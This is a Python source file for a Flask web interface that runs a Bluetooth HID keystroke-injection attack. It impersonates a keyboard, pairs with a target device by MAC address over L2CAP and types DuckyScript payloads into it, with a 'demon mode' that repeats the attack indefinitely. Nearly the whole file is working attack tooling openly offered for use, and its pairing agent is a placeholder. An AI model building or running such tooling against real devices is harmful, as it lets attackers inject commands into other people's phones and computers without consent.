#!/usr/bin/env python3
import binascii
import bluetooth
import sys
import time
import datetime
import logging
import argparse
import subprocess
import os
import threading
import queue
from multiprocessing import Process
from pydbus import SystemBus
from enum import Enum
from flask import Flask, render_template, jsonify, request, Response
from flask_cors import CORS

# ------------------------------------------------------------
# Original logging & color setup (simplified for web)
# ------------------------------------------------------------
logging.basicConfig(level=logging.INFO)
log = logging.getLogger(__name__)

# Custom log level for NOTICE
NOTICE_LEVEL = 25
logging.addLevelName(NOTICE_LEVEL, "NOTICE")
def notice(self, message, *args, **kwargs):
    if self.isEnabledFor(NOTICE_LEVEL):
        self._log(NOTICE_LEVEL, message, args, **kwargs)
logging.Logger.notice = notice

# Global log queue for SSE
log_queue = queue.Queue()

class QueueHandler(logging.Handler):
    def emit(self, record):
        log_queue.put(self.format(record))

# Attach queue handler to root logger
queue_handler = QueueHandler()
queue_handler.setFormatter(logging.Formatter("%(asctime)s - %(levelname)s - %(message)s"))
logging.getLogger().addHandler(queue_handler)

# ------------------------------------------------------------
# Original constants and classes (adapted slightly)
# ------------------------------------------------------------
class AnsiColorCode:
    RED = '\033[91m'
    GREEN = '\033[92m'
    YELLOW = '\033[93m'
    BLUE = '\033[94m'
    WHITE = '\033[97m'
    RESET = '\033[0m'

class ConnectionFailureException(Exception):
    pass

class ReconnectionRequiredException(Exception):
    def __init__(self, message, current_line=0, current_position=0):
        super().__init__(message)
        self.current_line = current_line
        self.current_position = current_position

class Modifier_Codes(Enum):
    CTRL = 0x01
    RIGHTCTRL = 0x10
    SHIFT = 0x02
    RIGHTSHIFT = 0x20
    ALT = 0x04
    RIGHTALT = 0x40
    GUI = 0x08
    WINDOWS = 0x08
    COMMAND = 0x08
    RIGHTGUI = 0x80

class Key_Codes(Enum):
    NONE = 0x00
    a = 0x04; b = 0x05; c = 0x06; d = 0x07; e = 0x08; f = 0x09; g = 0x0a; h = 0x0b
    i = 0x0c; j = 0x0d; k = 0x0e; l = 0x0f; m = 0x10; n = 0x11; o = 0x12; p = 0x13
    q = 0x14; r = 0x15; s = 0x16; t = 0x17; u = 0x18; v = 0x19; w = 0x1a; x = 0x1b
    y = 0x1c; z = 0x1d; _1 = 0x1e; _2 = 0x1f; _3 = 0x20; _4 = 0x21; _5 = 0x22; _6 = 0x23
    _7 = 0x24; _8 = 0x25; _9 = 0x26; _0 = 0x27; ENTER = 0x28; ESCAPE = 0x29; BACKSPACE = 0x2a
    TAB = 0x2b; SPACE = 0x2c; MINUS = 0x2d; EQUAL = 0x2e; LEFTBRACE = 0x2f; RIGHTBRACE = 0x30
    SEMICOLON = 0x33; COMMA = 0x36; PERIOD = 0x37; SLASH = 0x38; BACKSLASH = 0x31; GRAVE = 0x35
    APOSTROPHE = 0x34; DOT = 0x37; RIGHT = 0x4f; LEFT = 0x50; DOWN = 0x51; UP = 0x52
    CAPSLOCK = 0x39; VOLUME_UP = 0x3b; VOLUME_DOWN = 0xee
    EXCLAMATION_MARK = 0x1e; AT_SYMBOL = 0x1f; HASHTAG = 0x20; DOLLAR = 0x21
    PERCENT_SYMBOL = 0x22; CARET_SYMBOL = 0x23; AMPERSAND_SYMBOL = 0x24; ASTERISK_SYMBOL = 0x25
    OPEN_PARENTHESIS = 0x26; CLOSE_PARENTHESIS = 0x27; UNDERSCORE_SYMBOL = 0x2d
    QUOTE = 0x34; QUESTIONMARK = 0x38; KEYPADPLUS = 0x57

# ------------------------------------------------------------
# Helper functions from original
# ------------------------------------------------------------
def run(cmd):
    return subprocess.run(cmd, shell=True, capture_output=True, text=True)

def restart_bluetooth_daemon():
    subprocess.run(["sudo", "systemctl", "restart", "bluetooth"], check=False)
    time.sleep(2)

def is_valid_mac_address(mac):
    import re
    return re.match(r"^([0-9A-Fa-f]{2}:){5}([0-9A-Fa-f]{2})$", mac) is not None

def get_target_address():
    return input("Enter target MAC address: ").strip()

def read_duckyscript(filepath):
    try:
        with open(filepath, 'r') as f:
            return [line.rstrip('\n') for line in f]
    except Exception:
        return None

def char_to_key_code(char):
    shift_char_map = {
        '!': 'EXCLAMATION_MARK', '@': 'AT_SYMBOL', '#': 'HASHTAG', '$': 'DOLLAR',
        '%': 'PERCENT_SYMBOL', '^': 'CARET_SYMBOL', '&': 'AMPERSAND_SYMBOL',
        '*': 'ASTERISK_SYMBOL', '(': 'OPEN_PARENTHESIS', ')': 'CLOSE_PARENTHESIS',
        '_': 'UNDERSCORE_SYMBOL', '+': 'KEYPADPLUS', '{': 'LEFTBRACE', '}': 'RIGHTBRACE',
        ':': 'SEMICOLON', '\\': 'BACKSLASH', '"': 'QUOTE', '<': 'COMMA', '>': 'DOT',
        '?': 'QUESTIONMARK'
    }
    return shift_char_map.get(char)

# ------------------------------------------------------------
# Bluetooth classes (Adapter, L2CAP, PairingAgent etc.)
# ------------------------------------------------------------
class Adapter:
    def __init__(self, iface):
        self.iface = iface
        self.bus = SystemBus()
        self.adapter = self._get_adapter(iface)
    def _get_adapter(self, iface):
        try:
            return self.bus.get("org.bluez", f"/org/bluez/{iface}")
        except KeyError:
            raise ConnectionFailureException("Adapter not found")
    def refresh(self):
        self.adapter = self._get_adapter(self.iface)
    def power(self, powered, attempts=10, delay=1):
        for attempt in range(1, attempts+1):
            try:
                self.adapter.Powered = powered
                return
            except Exception as e:
                if "org.bluez.Error.Busy" not in str(e) or attempt == attempts:
                    raise
                time.sleep(delay)
                self.refresh()
    def set_property(self, prop, value):
        if prop == "name":
            subprocess.run(["sudo", "hciconfig", self.iface, "name", value], check=False)
        elif prop == "class":
            subprocess.run(["sudo", "hciconfig", self.iface, "class", f"0x{value:06x}"], check=False)
    def enable_ssp(self):
        subprocess.run(["sudo", "hciconfig", self.iface, "sspmode", "1"], check=False)

def agent_loop(target_path):
    """Placeholder – original agent_loop would be here."""
    log.debug(f"Agent loop started for {target_path}")
    time.sleep(3600)

class PairingAgent:
    def __init__(self, iface, target_addr):
        self.iface = iface
        self.target_addr = target_addr
        dev_name = "dev_%s" % target_addr.upper().replace(":", "_")
        self.target_path = "/org/bluez/%s/%s" % (iface, dev_name)
    def __enter__(self):
        self.agent = Process(target=agent_loop, args=(self.target_path,))
        self.agent.start()
        time.sleep(0.25)
        return self
    def __exit__(self, exc_type, exc_val, exc_tb):
        self.agent.kill()
        time.sleep(2)

def register_hid_profile(adapter_id, target_address):
    """Register HID profile via BlueZ (simplified)."""
    cmd = f"sudo btmgmt -i {adapter_id} add-device {target_address}"
    subprocess.run(cmd, shell=True, check=False)
    log.info(f"HID profile registered for {target_address}")

class L2CAPClient:
    def __init__(self, addr, port):
        self.addr = addr
        self.port = port
        self.connected = False
        self.sock = None
    def encode_keyboard_input(self, *args):
        keycodes = []
        flags = 0
        for a in args:
            if isinstance(a, Key_Codes):
                keycodes.append(a.value)
            elif isinstance(a, Modifier_Codes):
                flags |= a.value
        if len(keycodes) > 7:
            keycodes = keycodes[:7]
        keycodes += [0] * (7 - len(keycodes))
        return bytes([0xa1, 0x01, flags, 0x00] + keycodes)
    def connect(self, timeout=None):
        sock = bluetooth.BluetoothSocket(bluetooth.L2CAP)
        sock.settimeout(timeout)
        try:
            sock.connect((self.addr, self.port))
            sock.setblocking(0)
            self.sock = sock
            self.connected = True
            log.info(f"Connected to {self.addr}:{self.port}")
        except Exception as ex:
            self.connected = False
            raise ConnectionFailureException(f"Connection failed on port {self.port}: {ex}")
        return self.connected
    def close(self):
        if self.connected:
            self.sock.close()
        self.connected = False
    def send(self, data, retry=True):
        if not self.connected:
            if retry:
                raise ReconnectionRequiredException("Reconnection required")
            return False
        try:
            self.sock.send(data)
            return True
        except Exception:
            if retry:
                raise ReconnectionRequiredException("Send failed, reconnection required")
            return False
    def send_keypress(self, *args, delay=0.0001):
        if args:
            self.send(self.encode_keyboard_input(*args))
            time.sleep(delay)
            self.send(self.encode_keyboard_input())
        else:
            self.send(self.encode_keyboard_input())
        time.sleep(delay)
        return True
    def send_keyboard_combination(self, modifier, key, delay=0.004):
        press = self.encode_keyboard_input(modifier, key)
        self.send(press)
        time.sleep(delay)
        self.send(self.encode_keyboard_input())
        time.sleep(delay)

class L2CAPConnectionManager:
    def __init__(self, target_address):
        self.target_address = target_address
        self.clients = {}
    def create_connection(self, port):
        client = L2CAPClient(self.target_address, port)
        self.clients[port] = client
        return client
    def connect_all(self):
        success = True
        for client in self.clients.values():
            if not client.connect():
                success = False
        return success
    def close_all(self):
        for client in self.clients.values():
            client.close()

# ------------------------------------------------------------
# Duckyscript processor (adapted from original)
# ------------------------------------------------------------
def process_duckyscript(client, duckyscript, stop_event, current_line=0, current_position=0):
    """Process duckyscript lines, can be stopped via stop_event."""
    client.send_keypress('')  # empty report
    time.sleep(0.5)
    shift_required = "!@#$%^&*()_+{}|:\"<>?ABCDEFGHIJKLMNOPQRSTUVWXYZ"
    line_idx = current_line
    pos = current_position

    while line_idx < len(duckyscript) and not stop_event.is_set():
        line = duckyscript[line_idx]
        if line_idx == current_line and pos > 0:
            line = line[pos:]
        else:
            pos = 0
        line = line.strip()
        log.info(f"Processing: {line}")
        if not line or line.startswith("REM"):
            line_idx += 1
            continue

        # Handle commands
        if line.startswith("DELAY"):
            try:
                delay_ms = int(line.split()[1])
                time.sleep(delay_ms / 1000.0)
            except:
                pass
            line_idx += 1
            continue
        if line.startswith("STRING"):
            text = line[7:]
            for char_idx, char in enumerate(text):
                if stop_event.is_set():
                    return
                try:
                    if char.isdigit():
                        kc = getattr(Key_Codes, f"_{char}")
                        client.send_keypress(kc)
                    elif char == " ":
                        client.send_keypress(Key_Codes.SPACE)
                    elif char in shift_required:
                        kc_name = char_to_key_code(char)
                        if kc_name:
                            kc = getattr(Key_Codes, kc_name)
                            client.send_keyboard_combination(Modifier_Codes.SHIFT, kc)
                        else:
                            log.warning(f"Unsupported char '{char}'")
                    elif char.isalpha():
                        kc = getattr(Key_Codes, char.lower())
                        if char.isupper():
                            client.send_keyboard_combination(Modifier_Codes.SHIFT, kc)
                        else:
                            client.send_keypress(kc)
                    else:
                        log.warning(f"Unsupported char '{char}'")
                except AttributeError:
                    log.warning(f"Unknown key for '{char}'")
                pos = char_idx + 1
            line_idx += 1
            pos = 0
            continue
        if line.startswith("ENTER"):
            client.send_keypress(Key_Codes.ENTER)
            line_idx += 1
            continue
        if line.startswith("TAB"):
            client.send_keypress(Key_Codes.TAB)
            line_idx += 1
            continue
        # Simple modifier combinations (e.g., "CTRL c")
        parts = line.split()
        if len(parts) == 2 and parts[0] in ["CTRL","ALT","SHIFT","GUI"]:
            mod = getattr(Modifier_Codes, parts[0].upper())
            key = getattr(Key_Codes, parts[1].lower())
            client.send_keyboard_combination(mod, key)
            line_idx += 1
            continue
        # If nothing matched, just skip
        line_idx += 1

# ------------------------------------------------------------
# Attack runner (supports demon mode)
# ------------------------------------------------------------
class AttackRunner:
    def __init__(self):
        self.thread = None
        self.stop_event = threading.Event()
        self.is_running = False
        self.adapter_id = None
        self.target = None
        self.payload_path = None
        self.demon_mode = False
        self.duckyscript = None

    def start(self, adapter_id, target, payload_path, demon_mode):
        if self.is_running:
            return False
        self.adapter_id = adapter_id
        self.target = target
        self.payload_path = payload_path
        self.demon_mode = demon_mode
        self.duckyscript = read_duckyscript(payload_path)
        if not self.duckyscript:
            log.error("Invalid payload file")
            return False
        self.stop_event.clear()
        self.thread = threading.Thread(target=self._attack_loop, daemon=True)
        self.thread.start()
        self.is_running = True
        return True

    def stop(self):
        if not self.is_running:
            return
        self.stop_event.set()
        if self.thread:
            self.thread.join(timeout=5)
        self.is_running = False
        log.info("Attack stopped")

    def _attack_loop(self):
        """Main loop: connect, run script, repeat if demon_mode."""
        while not self.stop_event.is_set():
            try:
                # Setup Bluetooth
                subprocess.run(["sudo", "hciconfig", self.adapter_id, "up"], check=False)
                restart_bluetooth_daemon()
                time.sleep(2)
                register_hid_profile(self.adapter_id, self.target)
                adapter = Adapter(self.adapter_id)
                adapter.power(True)
                adapter.set_property("name", "Robot POC")
                adapter.set_property("class", 0x002540)
                adapter.enable_ssp()

                # Pairing agent and connections
                with PairingAgent(self.adapter_id, self.target):
                    cm = L2CAPConnectionManager(self.target)
                    cm.create_connection(1)   # SDP
                    cm.create_connection(17)  # HID Control
                    cm.create_connection(19)  # HID Interrupt
                    if not cm.connect_all():
                        raise ConnectionFailureException("Could not connect to all ports")
                    hid_client = cm.clients[19]
                    log.info("Connected, executing payload...")
                    process_duckyscript(hid_client, self.duckyscript, self.stop_event)
                    cm.close_all()
                log.info("Payload finished.")
                if not self.demon_mode:
                    break
                else:
                    log.info("Demon mode: restarting attack in 5 seconds...")
                    time.sleep(5)
            except ReconnectionRequiredException as e:
                log.warning(f"Reconnection required: {e}")
                time.sleep(3)
            except Exception as e:
                log.error(f"Attack error: {e}")
                if not self.demon_mode:
                    break
                time.sleep(5)
        self.is_running = False

# ------------------------------------------------------------
# Flask web server
# ------------------------------------------------------------
app = Flask(__name__)
CORS(app)

attack_runner = AttackRunner()

@app.route('/')
def index():
    return render_template('index.html')

@app.route('/api/list_adapters')
def list_adapters():
    result = subprocess.run(['hciconfig'], capture_output=True, text=True)
    adapters = []
    for line in result.stdout.splitlines():
        if line.startswith('hci'):
            adapters.append(line.split(':')[0])
    return jsonify(adapters)

@app.route('/api/list_payloads')
def list_payloads():
    payload_dir = os.path.join(os.path.dirname(__file__), 'payloads')
    if not os.path.isdir(payload_dir):
        return jsonify([])
    files = [f for f in os.listdir(payload_dir) if os.path.isfile(os.path.join(payload_dir, f))]
    return jsonify(files)

@app.route('/api/status')
def status():
    return jsonify({
        'running': attack_runner.is_running,
        'demon_mode': attack_runner.demon_mode if attack_runner.is_running else False,
        'target': attack_runner.target if attack_runner.is_running else None,
        'payload': attack_runner.payload_path if attack_runner.is_running else None
    })

@app.route('/api/start', methods=['POST'])
def start_attack():
    data = request.json
    adapter = data.get('adapter')
    target = data.get('target')
    payload = data.get('payload')
    demon = data.get('demon_mode', False)
    if not adapter or not target or not payload:
        return jsonify({'error': 'Missing parameters'}), 400
    if not is_valid_mac_address(target):
        return jsonify({'error': 'Invalid MAC address'}), 400
    payload_path = os.path.join(os.path.dirname(__file__), 'payloads', payload)
    if not os.path.exists(payload_path):
        return jsonify({'error': 'Payload file not found'}), 400
    if attack_runner.is_running:
        attack_runner.stop()
    success = attack_runner.start(adapter, target, payload_path, demon)
    if success:
        return jsonify({'status': 'started'})
    else:
        return jsonify({'error': 'Failed to start attack'}), 500

@app.route('/api/stop', methods=['POST'])
def stop_attack():
    attack_runner.stop()
    return jsonify({'status': 'stopped'})

@app.route('/logs')
def stream_logs():
    def generate():
        while True:
            try:
                msg = log_queue.get(timeout=1)
                yield f"data: {msg}\n\n"
            except queue.Empty:
                yield "data: \n\n"
    return Response(generate(), mimetype="text/event-stream")

if __name__ == '__main__':
    # Ensure payloads folder exists
    os.makedirs('payloads', exist_ok=True)
    print("[*] Starting Flask HID attack GUI (hacker style)")
    print("[*] Access http://127.0.0.1:5000")
    app.run(host='0.0.0.0', port=5000, debug=False, threaded=True)